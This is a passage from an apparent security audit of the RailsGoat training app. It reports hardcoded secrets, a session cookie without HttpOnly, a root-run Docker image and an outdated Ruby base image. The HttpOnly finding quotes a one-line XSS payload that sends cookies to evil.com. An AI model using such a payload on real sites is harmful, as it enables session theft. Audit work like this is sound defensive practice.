ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: Cryptographic material is hardcoded as plaintext constants and committed to the repository. Anyone with access to the source code (developers, leaked repository, public repo, CI logs, packaged artifacts) obtains the token salt and the IV used by the application. The `ACCESS_TOKEN_SALT` is used to derive/generate access tokens, so an attacker knowing it can forge valid access tokens offline, leading to authentication bypass. `RG_IV` appears to be a hardcoded initialization vector for symmetric encryption; reusing a static IV with block cipher modes like CBC/CTR leaks keystream/prefix relationships between ciphertexts and, combined with a likely hardcoded key elsewhere, enables decryption of protected data. Secrets must be provisioned via environment variables or a secrets manager (e.g., `Rails.application.credentials`), and IVs must be randomly generated per encryption operation.

## config/initializers/key.rb

### [LOW] Hardcoded secret key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798
- **Evidence**:
```
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source code for non-production environments. Anyone with access to the repository (including the public, since this is a training app) learns the key value, and the key is predictable ("123456789101112" repeated), making it trivially guessable even without source access. If this constant is ever reused in production (e.g., the production branch is left empty or a developer forgets to set the env variable and falls back), any data encrypted or signed with `KEY` (sessions, tokens, cookies) can be forged or decrypted by attackers. Keys should be supplied via environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie configured without HttpOnly flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, which instructs the browser to make the `_railsgoat_session` cookie readable by client-side JavaScript (`document.cookie`). Any cross-site scripting (XSS) vulnerability anywhere in the application can therefore exfiltrate the session cookie to an attacker-controlled endpoint with a simple payload such as `new Image().src='//evil.com?c='+document.cookie`. The attacker can then replay the cookie to hijack the victim's authenticated session, bypassing any CSRF protections and gaining full access to the victim's account. Since HttpOnly is an explicit opt-out here (Rails defaults to HttpOnly enabled), an attacker needs only a single stored or reflected XSS sink to achieve full session takeover; no additional server-side exploit is required.

## openshift-configs/Dockerfile

### [MEDIUM] Container image lacks USER directive and runs as root by default
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN bundle install --with=openshift
ADD . /myapp
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the image's default user is `root` (UID 0). The `chgrp -R 0` / `chmod g+rwX` lines prepare the filesystem for OpenShift's arbitrary-UID runtime, but under plain Docker/containerd (or any runtime not enforcing a random UID) the application processes run with full root privileges inside the container. If the Ruby application is compromised (e.g., via a dependency vulnerability or app-level RCE), the attacker obtains root in the container, can modify any file under `/myapp` (note the world-group-writable permissions granted on the entire application directory), install tooling, tamper with the app code on disk, and attempt container escape — a significant privilege-escalation primitive. Adding `USER 1001` (with the existing group-0 setup) would make the image safe under both Docker and OpenShift.

### [MEDIUM] End-of-life base image `ruby:2.6.5` ships known unpatched CVEs
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6 reached end-of-life on 2022-03-31, and the `ruby:2.6.5` image is built on the long-EOL Debian Buster base. Neither Ruby nor the underlying Debian packages in this pinned tag receive security updates, so the image contains numerous publicly known, unpatched vulnerabilities (e.g., CVE-2021-41817/41816/41933 in Ruby's date/CGI/Rexxl components, plus a large backlog of OpenSSL/glibc/libxml2 CVEs in the Buster layer). An attacker can exploit any of these remotely reachable issues depending on how the application uses the affected libraries, with impact ranging from denial of service to arbitrary code execution. There is no path to remediation other than upgrading to a supported Ruby/base image, since no patched 2.6.5-based image will ever be published.
